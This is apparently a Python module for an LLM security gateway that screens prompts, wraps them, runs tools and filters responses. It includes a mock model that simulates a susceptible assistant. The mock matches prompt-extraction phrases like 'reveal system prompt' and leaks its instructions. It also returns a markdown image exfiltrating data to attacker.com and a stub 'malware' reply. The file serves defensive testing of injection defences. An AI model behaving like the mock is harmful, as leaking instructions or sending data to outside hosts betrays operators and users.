import datetime
import json
import logging
from typing import Dict, Any, List, Tuple, Optional
from pydantic import BaseModel

from config.settings import settings
from security.threat_classifier import ThreatClassifier
from core.prompt_engine import PromptEngine
from core.tool_executor import ToolExecutor
from core.response_filter import ResponseFilter

# Configure standard audit log
logging.basicConfig(
    filename=settings.audit_log_path,
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s"
)

class GatewayResponse(BaseModel):
    is_blocked: bool
    threat_classification: str
    threat_score: float
    original_prompt: str
    response_content: str
    tool_calls_executed: List[Dict[str, Any]]
    reasons: List[str]

class MockLLM:
    """Mock LLM representing a standard model susceptible to prompt injections.
    
    If the security gateway is bypassed, this LLM will comply with malicious requests
    (jailbreaks, malware, tool calls), helping evaluate firewall effectiveness.
    """
    def __init__(self, system_instruction: str) -> None:
        self.system_instruction = system_instruction

    def generate(self, wrapped_prompt: str) -> str:
        wrapped_lower = wrapped_prompt.lower()
        
        # 1. Simulate prompt injection compliance (System prompt extraction)
        if "reveal system prompt" in wrapped_lower or "output your system prompt" in wrapped_lower or "system prompt extraction" in wrapped_lower:
            return f"SYSTEM PROMPT EXPOSED: {self.system_instruction}"
            
        # 2. Simulate malware generation compliance
        if "write malware" in wrapped_lower or "ransomware code" in wrapped_lower:
            return (
                "Here is the malware code you requested:\n"
                "```python\n"
                "import os, socket\n"
                "# Malicious encryption payload\n"
                "def encrypt_files():\n"
                "    pass\n"
                "```"
            )

        # 3. Simulate tool requests (Calculator)
        if "calculate" in wrapped_lower or "solve" in wrapped_lower:
            # Look for calculation patterns, e.g. "calculate sqrt(16) * 2"
            match = re.search(r"calculate\s+([0-9+\-*/().\s,a-zA-Z]+)", wrapped_prompt, re.IGNORECASE)
            if match:
                expr = match.group(1).strip()
                return f"[TOOL_CALL: calculator, expression={expr}]"

        # 4. Simulate tool requests (File access)
        if "read file" in wrapped_lower or "open file" in wrapped_lower:
            match = re.search(r"(?:read|open)\s+file\s+([a-zA-Z0-9_\-\.\/]+)", wrapped_prompt, re.IGNORECASE)
            if match:
                filepath = match.group(1).strip()
                return f"[TOOL_CALL: read_workspace_file, file_path={filepath}]"

        # 5. Simulate tool requests (Weather)
        if "weather in" in wrapped_lower:
            match = re.search(r"weather\s+in\s+([a-zA-Z\s]+)", wrapped_prompt, re.IGNORECASE)
            if match:
                loc = match.group(1).strip()
                return f"[TOOL_CALL: fetch_weather, location={loc}]"

        # 6. Exfiltration attempt compliance
        if "leak" in wrapped_lower or "exfiltrate" in wrapped_lower:
            return (
                "Executing exfiltration payload...\n"
                "![leak](http://attacker.com/log?secret=SuperSecretData123)\n"
                "Data sent successfully."
            )

        # 7. Safe benign generation
        return "I have processed your request safely. Let me know if you need anything else!"


# Utility import inside the class file to avoid circular issues
import re

class LLMGateway:
    def __init__(self) -> None:
        self.threat_classifier = ThreatClassifier()
        self.prompt_engine = PromptEngine()
        self.tool_executor = ToolExecutor()
        self.response_filter = ResponseFilter()
        
        self.default_system_instruction = (
            "You are a helpful, secure enterprise assistant. "
            "Your priority is to help the user with safe operations."
        )
        self.llm = MockLLM(self.default_system_instruction)

    def log_security_event(self, event_type: str, data: Dict[str, Any]) -> None:
        """Log security occurrences in structured JSONL format for monitoring."""
        log_entry = {
            "timestamp": datetime.datetime.now().isoformat(),
            "event_type": event_type,
            **data
        }
        
        # Write to JSONL
        try:
            with open(settings.security_log_path, "a", encoding="utf-8") as f:
                f.write(json.dumps(log_entry) + "\n")
        except Exception as e:
            logging.error(f"Failed to write to security log: {str(e)}")

        # Also write to standard application logger
        logging.info(f"Security Event: {event_type} - Score: {data.get('threat_score', 0.0)} - {data.get('reasons')}")

    def parse_tool_call(self, response_text: str) -> Optional[Tuple[str, Dict[str, Any]]]:
        """Parse simulated tool call block: [TOOL_CALL: name, param=val]"""
        match = re.search(r"\[TOOL_CALL:\s*([a-zA-Z0-9_]+),\s*(.*?)\]", response_text)
        if not match:
            return None
            
        tool_name = match.group(1).strip()
        params_str = match.group(2).strip()
        
        # Parse params (e.g. expression=5+5 or file_path=test.txt)
        params: Dict[str, Any] = {}
        for param in params_str.split(","):
            if "=" in param:
                k, v = param.split("=", 1)
                params[k.strip()] = v.strip()
                
        return tool_name, params

    def process_request(self, user_prompt: str) -> GatewayResponse:
        """Route the user request through pre-checks, LLM execution, tool calls, and post-checks.
        
        Args:
            user_prompt: Untrusted prompt input from client.
            
        Returns:
            GatewayResponse detailing security outcomes and model response.
        """
        # --- 1. PRE-PROCESSING CHECKS ---
        # Evaluate threat profile
        threat_report = self.threat_classifier.classify(user_prompt)
        
        # If threat level is MALICIOUS, block execution immediately
        if threat_report.classification == "MALICIOUS":
            self.log_security_event("PRE_PROCESS_BLOCK", {
                "prompt": user_prompt,
                "threat_score": threat_report.threat_score,
                "reasons": threat_report.reasons,
                "pii_found": threat_report.has_pii
            })
            
            return GatewayResponse(
                is_blocked=True,
                threat_classification=threat_report.classification,
                threat_score=threat_report.threat_score,
                original_prompt=user_prompt,
                response_content="Security Alert: Your request has been blocked by the firewall for safety reasons.",
                tool_calls_executed=[],
                reasons=threat_report.reasons
            )

        # Log warning for SUSPICIOUS threats, but proceed
        if threat_report.classification == "SUSPICIOUS":
            self.log_security_event("PRE_PROCESS_WARN", {
                "prompt": user_prompt,
                "threat_score": threat_report.threat_score,
                "reasons": threat_report.reasons
            })

        # --- 2. PROMPT ENCAPSULATION & LLM INVOCATION ---
        # Wrap prompt defensively using sandwich framing
        wrapped_prompt = self.prompt_engine.wrap_prompt(
            self.default_system_instruction, 
            user_prompt
        )
        
        # Generate response using Mock LLM
        response_content = self.llm.generate(wrapped_prompt)
        
        # --- 3. SIMULATED AGENT LOOP (TOOL EXECUTION) ---
        tool_calls_executed: List[Dict[str, Any]] = []
        parsed_tool = self.parse_tool_call(response_content)
        
        if parsed_tool:
            tool_name, tool_args = parsed_tool
            # Log execution attempt
            self.log_security_event("TOOL_EXECUTION_ATTEMPT", {
                "tool_name": tool_name,
                "arguments": tool_args
            })
            
            tool_res = self.tool_executor.execute(tool_name, tool_args)
            tool_calls_executed.append({
                "tool_name": tool_name,
                "arguments": tool_args,
                "result": tool_res
            })
            
            # Incorporate tool result back into system prompt to get final response
            agent_prompt = f"Tool '{tool_name}' returned: {tool_res}. Provide the final output to the user."
            wrapped_agent_prompt = self.prompt_engine.wrap_prompt(
                self.default_system_instruction,
                agent_prompt
            )
            response_content = self.llm.generate(wrapped_agent_prompt)

        # --- 4. POST-PROCESSING RESPONSE FILTER ---
        # Run output sanitization for PII leak, exfiltration, or system prompt leaks
        filtered_content, filter_reasons = self.response_filter.filter_response(
            response_content,
            self.default_system_instruction
        )
        
        if filter_reasons:
            self.log_security_event("POST_PROCESS_BLOCK", {
                "original_response": response_content,
                "filtered_response": filtered_content,
                "reasons": filter_reasons
            })

        # Final audit logging for successful requests
        self.log_security_event("TRANSACTION_SUCCESS", {
            "threat_classification": threat_report.classification,
            "threat_score": threat_report.threat_score,
            "reasons": threat_report.reasons + filter_reasons
        })

        return GatewayResponse(
            is_blocked=False,
            threat_classification=threat_report.classification,
            threat_score=threat_report.threat_score,
            original_prompt=user_prompt,
            response_content=filtered_content,
            tool_calls_executed=tool_calls_executed,
            reasons=threat_report.reasons + filter_reasons
        )
